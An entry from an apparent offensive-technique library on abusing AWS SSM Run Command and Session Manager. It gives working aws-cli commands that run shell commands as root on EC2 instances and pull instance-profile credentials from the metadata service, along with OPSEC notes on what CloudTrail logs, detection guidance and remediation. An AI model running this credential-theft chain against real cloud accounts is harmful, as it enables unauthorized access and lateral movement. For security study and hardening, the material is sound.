---
id: CLOUD-AWS-SSM-EC2-COMMAND-EXEC
title: "AWS SSM Run Command & EC2 Instance Profile Abuse"
category: cloud
attack: ["T1651", "T1552.005", "T1078.004", "T1059.004", "T1059.001"]
platforms: ["cloud", "linux", "windows"]
tags: ["aws", "ssm", "ec2", "lateral-movement", "instance-profile"]
tools: ["aws-cli", "pacu", "session-manager-plugin"]
risk: high
---
# AWS SSM Run Command & EC2 Instance Profile Abuse

> **ATT&CK:** T1651, T1552.005, T1078.004, T1059.004, T1059.001 · **Category:** Cloud · **Platforms:** cloud, linux, windows · **OPSEC risk:** high

## Overview

A principal holding ssm:SendCommand or ssm:StartSession can execute arbitrary OS commands on any SSM-managed EC2 instance with no SSH, key pair, or inbound port. The SSM agent runs as root/SYSTEM, so this is immediate code execution on the host; from there you steal the instance-profile credentials from IMDS and pivot into the account as that role. It is one of the quietest lateral-movement paths in AWS because it rides a legitimate management channel.

## Commands

```bash
# Confirm the account ID and ARN your credentials map to.
aws sts get-caller-identity
# List SSM-managed instances you can target (needs ssm:DescribeInstanceInformation).
aws ssm describe-instance-information --query 'InstanceInformationList[].[InstanceId,PlatformType,IPAddress]' --output table --region <REGION>
# Run commands as root on a Linux instance; IMDSv2-aware chain that lists the attached role then prints its instance-profile credentials.
aws ssm send-command --document-name "AWS-RunShellScript" --targets "Key=InstanceIds,Values=<INSTANCE_ID>" --parameters 'commands=["id","TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H \"X-aws-ec2-metadata-token-ttl-seconds: 60\"); ROLE=$(curl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" http://169.254.169.254/latest/meta-data/iam/security-credentials/); curl -s -H \"X-aws-ec2-metadata-token: $TOKEN\" http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE"]' --region <REGION>
# Read stdout of the command (the exfiltrated role credentials).
aws ssm get-command-invocation --command-id <COMMAND_ID> --instance-id <INSTANCE_ID> --region <REGION>
# Interactive shell via Session Manager (needs the session-manager-plugin); the StartSession API call is in CloudTrail but typed commands are not unless session logging is enabled.
aws ssm start-session --target <INSTANCE_ID> --region <REGION>
# Windows equivalent, executes as SYSTEM via PowerShell.
aws ssm send-command --document-name "AWS-RunPowerShellScript" --targets "Key=InstanceIds,Values=<INSTANCE_ID>" --parameters 'commands=["whoami"]' --region <REGION>
```

## Detection & OPSEC

Every SSM call is a CloudTrail management event (eventSource ssm.amazonaws.com): SendCommand, StartSession and GetCommandInvocation carry the document name and target instance IDs in requestParameters plus the full userIdentity/sourceIPAddress. On the instance the agent logs to /var/log/amazon/ssm/ (Linux) and the Windows event log, and Session Manager can be configured to ship full session transcripts to S3/CloudWatch Logs. GuardDuty has no dedicated SSM finding, but the downstream role use fires Discovery/PrivilegeEscalation findings and exfiltrated instance-profile creds used off-host trigger UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration. High-signal detections: SendCommand from an unusual principal/IP, and the AWS-RunShellScript document executing a metadata-service request. Noisy in a monitored account; StartSession is slightly quieter than SendCommand because the typed commands are not captured in CloudTrail.

## Remediation

Scope ssm:SendCommand and ssm:StartSession to specific instances/tags with IAM conditions (e.g. ssm:resourceTag) and never grant them account-wide to non-admins. Enable Session Manager logging (S3 + CloudWatch with KMS) and Run Command output logging so executed commands are captured. Use SCPs to deny SSM write actions for principals that do not operate instances, enable GuardDuty, and alert via EventBridge on SendCommand/StartSession by unexpected principals and on documents that read the metadata service. Enforce IMDSv2 with a hop limit of 1 to blunt the follow-on credential theft.

## References

- https://attack.mitre.org/techniques/T1651/
- https://cloud.hacktricks.wiki/en/pentesting-cloud/aws-security/aws-post-exploitation/aws-ssm-post-exploitation.html
- https://docs.aws.amazon.com/systems-manager/latest/userguide/run-command.html

